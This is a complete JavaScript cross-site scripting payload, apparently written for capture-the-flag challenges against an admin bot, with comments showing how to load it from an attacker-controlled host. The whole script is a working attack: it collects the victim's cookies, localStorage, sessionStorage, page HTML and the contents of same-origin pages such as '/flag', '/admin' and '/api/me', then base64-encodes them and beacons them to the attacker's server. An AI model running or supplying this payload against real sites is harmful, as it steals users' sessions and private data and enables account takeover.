// Load with: <script src=//ATT/www/xss.js></script>   or   import('//ATT/www/xss.js')
// Sends what the victim (bot) can see back to the listener. Set ATT to your public URL.
(async () => {
  // classic <script src>: currentScript. dynamic import(): recover our own URL from a stack trace.
  const self_url = (document.currentScript && document.currentScript.src) ||
    (new Error().stack.match(/https?:\/\/[^\s)]+?\/www\/xss\.js/) || [])[0];
  const ATT = self_url ? new URL(self_url).origin : 'https://CHANGE-ME';
  const b64 = s => btoa(unescape(encodeURIComponent(s)));
  const send = (tag, data) => {
    const body = b64(String(data));
    // sendBeacon and no-cors fetch survive navigation and need no CORS; img is the fallback
    try { navigator.sendBeacon(`${ATT}/x?t=${tag}`, body); } catch (e) {}
    try { fetch(`${ATT}/x?t=${tag}`, { method: 'POST', mode: 'no-cors', body }); } catch (e) {}
    if (body.length < 1800) new Image().src = `${ATT}/x?t=${tag}&d=${encodeURIComponent(body)}`;
  };

  send('loc', location.href);
  send('cookie', document.cookie);
  send('ls', JSON.stringify(Object.assign({}, localStorage)));
  send('ss', JSON.stringify(Object.assign({}, sessionStorage)));
  send('dom', document.documentElement.outerHTML.slice(0, 20000));

  // Same-origin pages the bot can read but you cannot. Edit the list.
  for (const path of ['/', '/flag', '/admin', '/api/me', '/profile', '/notes']) {
    try {
      const r = await fetch(path, { credentials: 'include' });
      send('fetch:' + path + ':' + r.status, (await r.text()).slice(0, 20000));
    } catch (e) { send('err:' + path, e); }
  }
})();
